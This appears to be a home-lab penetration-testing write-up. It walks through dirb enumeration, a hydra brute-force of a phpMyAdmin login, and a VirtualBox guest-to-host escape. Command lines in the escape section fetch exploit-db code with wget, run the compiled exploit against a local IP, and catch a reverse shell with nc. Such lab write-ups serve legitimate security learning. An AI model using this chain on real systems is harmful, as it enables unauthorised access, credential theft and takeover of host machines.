For you to be able to escape the system you need to have root privileges on the guest ubuntu server and it needs to be on the same network as the Host ubuntu desktop VM. 
Video guide: [[Kali-lab - VMware Workstation 2022-12-07 05-28-33.mp4 - Google Drive](https://drive.google.com/file/d/1i5eHkz-9JETT5ta2Ob01Z8Px--EsMotL/view?usp=sharing)](https://drive.google.com/file/d/1i5eHkz-9JETT5ta2Ob01Z8Px--EsMotL/view?usp=sharing)
Enumeration:

We used dirb to find out what the webserver was being used for.

![](https://lh6.googleusercontent.com/jtw4IkQy6brBObAhgazuaBlEUaZo16b1n_H2MNMlRtbJFcIohT9PYBrkX-0q5_t-NJ0fwYdNMCucvghgzMGo3sDIfHzKPEXGl27BfGG2hT136xAnm9PX_y3lf6ozs-pTs7FT9DrdQzWXZC_0WNWVhlnkCT5CrGUqG7nJje9R76AVqsQUVcZtmiSgPo6Mng)

![](https://lh6.googleusercontent.com/yFdQGlEeBiNU9vkZd2nZn8L3lgb-i4aDftIAPQe-8J-z9EzXqMZamyWLdIyRcFNyR6B-tyoRv6DjU_KZnVRT7yvw3TdTJUy-qyd09tT3xSC0W-hdMb5jOcAe0W0g6qbVDuEdvvq_leYGRus59VA3jQcU3hHHK_aWgfAJbrF3OxmiRidgoclRpo6_vK_PVg)

The dirb results showed that phpmyadmin was being used and was accessible to people outside of the scope.

![](https://lh5.googleusercontent.com/MhUfYW8mioCNw7gU4b1TrAf6kD6xaDm_LcNcAD5b7yRvDt0mfnJSxcM2NRRYaoGwrJpALkG6p0P-iWMYLyRemH_YPBQDpauprixRJG9tTi_zMRerxQdjaVaWbd7993RXTFGIpnkXl-2wG2yLBmeIjrBAKxYqUWKutfNnz0R13hFZgjoGw0Aokco2_4_z0A)

A quick look into the source code for the index.php showed that this application uses the POST method to convey information about it’s logins. This is crucial because we need to know which HTTP method is being used if we want to brute force our way through the login screen.

![](https://lh5.googleusercontent.com/-Lujra5M4X_ynSbzAQ3ll1ZijMUCnQZQqmUkAWR_GQT_4WFndV6zPViIvom-WvTtV_3fGNFcqPk-97dlAuH13aFgAngfA6ues7Qz7r9XgMidkvSwUpfGjHr1au9WPqf-Z8OCfsPYLq1eweNlAggpBEdgbpxCzpRQxjxdyJDUp3wJVvgr4fcYa4Wk2oW7yg)

We tried wrong credentials so we could get the request payload.

![](https://lh5.googleusercontent.com/7ovx7-1vxDejfG5KEaEqP93tx-VGTKpd6jee0CSHtKRaiLgNs1HLxH0UO9gaPWSCG8fXnXA1kKbPtZPVumA43cvkU4CTI-kADdFF1tztGkcItt_EWiGSZG5cPxWLL7mgjeku52w8fITVAfVZeLkyRLuwLYy3297zse1phvNr6sNMrotHXlf5isUwP_g21w)

That was the last piece of information needed for our brute force attack. Now all we have to do is build the command and execute it.

![](https://lh5.googleusercontent.com/53wEkFcvCkYQwuUFLqQ30hWfkWveI-Er2rFpiYw2bOorL3VrHQK4n_t6eYeCGygcuMKzmsMLx-krewh6zlgMKjiPBx3AALJXNphILB2dYFDROwag2Woo9PeKn5Ib3WxmkTXPUhjk7YwDMaaVRxzPr6D3LXvJD8vNmWv_ADM-gOG0LkOGcE1BmBo9Mb_NZQ)

The hydra attack revealed that the password for root is 123.

These credentials gave us access to phpmyadmin

![](https://lh4.googleusercontent.com/-8sA7sYmEgs7O3f_e1LhdliSpd0AA_D4NsrcZ8zH-X1zuHaL7g6odkRbjZlvSLQZLcEAqggjxY3jRPfaG4AhNmAf4MDCdWhFHFJF0Gk35qCGnHXi7lceS6eYeooc8trOB6h1VpklygR5kmqZaT3yCDdkRqKvdZMIc9PuScP1XrJwngdj8SD5WfPvM14AKw)

![](https://lh4.googleusercontent.com/puX7HWZz9E8qcB-HXtzBkEsAfYEr086Au2SiIUQbsac-WJh8jSaYfkTlW67XH5XCWSsvxXBnBE7zT7rv_B1q8DmlH5Xd3eE_dWu9sTD0VGoX3tDzW_uxGMnGtaQU3NNM9W74wjdGKYU_Le3jmO8V2eMPufCKt1BNxnA88wu1mS0qbLQvNvVJaT1r30PDvQ)

There is a database in there called ultradev_only. It must be pretty important.

![](https://lh3.googleusercontent.com/Urn5rTzLMr6A-mb_j9UN5rbh8mwDG_jmaTwzVDmTiAafNhs3C5Uy4SdFJ8Qa1IFOVIbNoaH5Khhvoz_fhvGQZl5kj4pfC8kYt_G8iGTSp91kMUMNYYr-BhU6Fy65vWOaF3L0lCrRX1jcCgVou-LJbCuHBTPwUahTAVImwhDTPrZsZLgbKMycclqzVQajSw)

Apparently Dave has been using the same server to host his password manager as well. This also gives us more information about our environment. The web server is inside a Virtual Box instance. In order to get the loot, we will have to escape the VM.

## Virtual Machine Escape

Now we have access to the virtual box that is running on our victims machine. (ssh)

![](https://lh5.googleusercontent.com/A_yq3UOmKUPMjQI1AuJhLKZ8NEqJptOwxKQZHgBvXRuFJ9F5PsMO7NSo3sLnoYH1XKRAqNSpvFckb7Mh5LzwO2ly8bwh2wp0VBf31CH_1-WvzTAgE-qSZPlGqHYq2s7k6wjwT5sPF0ZJwOODdnsx0LuCRSEJjYKgGH9sU6fYwnXyYsVBS4gOsHEj7TplcA)

We need to grab the exploits code from github.

![](https://lh5.googleusercontent.com/nkLAjHWjistjfZsGqpkBK5u-aVav4upq4ItdG3KDJ_XWnbV8Bsiq6Nnsb7XsZ46gTETjhvde5B88Yda4vvmzhdHsKbJjN8O_XkS4vJjEX79o7n_uUSP3fuVHr806P8gR52f5v6qLKtbub2hMl-uVGWXKcNAiUkGRDMi_eUuKBmvLSlHOF1dmOelvUOQIlQ)

Wget  https://gitlab.com/exploit-database/exploitdb-bin-sploits/-/raw/main/bin-sploits/45372.zip

Unzip the file and cd into the directory. We now use the command make to turn the code into an executable.

Now we can set up the exploit, type the following command to execute the attack but DO NOT EXECUTE YET

![](https://lh5.googleusercontent.com/CYn9uBGDbZo4NcYw1EJjHfxPPdtX8UvHIezSajS-xRfQJ07p-MVuRQ3qF84zXbxFYTNSbPdMxZpI-wYP3L_IQLnPLwCPVYCnmcTNXnswQKBw-RDTEQw45N-zHSkdvJH9CkDKx7hUWY5NkYLRE11FUV5_YIE_lYnnUGAzdtOhMQt_iAQhGuNDhUZbNsSv1Q)

Sudo ./exploit 192.168.1.17 7777

Now open a secondary terminal and ssh into the virtual box. We will use this terminal to catch the reverse shell that is being created by the exploit

![](https://lh4.googleusercontent.com/--1Wwosm8noxiu9Vy-jAvQl9E5dcAIAW5Jz-EYmFypL9ma-UPkx-QmQS3hDAB7pFvxazbgUioTEQ1MmcTVDA86_7VydEMY8P5t8PfXTZbhHM5tnWvX1ASPnXeOuV17sZ31qaytQn-7_l_Mw4TPK_lz4oCfYR04jKzh6n9P9cNNCY1x_aYz-oE86ajqUUYA)

Nc -vvv -l -p 7777

NOW WE CAN EXECUTE THE EXPLOIT

In the second window, we should have full access to the hypervisors machine. 

![](https://lh6.googleusercontent.com/gUEvtT7nPyKqX8ImaB6pYyl4H9DUZbqquyTZjRTOLfvN6MF6TYY9zmL7ai8AKxaaMa3PquKvSKbF8WVkbiZtqdqU2UYhyQcjXqme0M3JTKMu-VH2KM88voszi_GKVw2WyehIbYExiPMc6_o4tFOlDC9A5MjIbK7R4WaqtRVAIWf19Wi8h-uHuxxWoS50OQ)**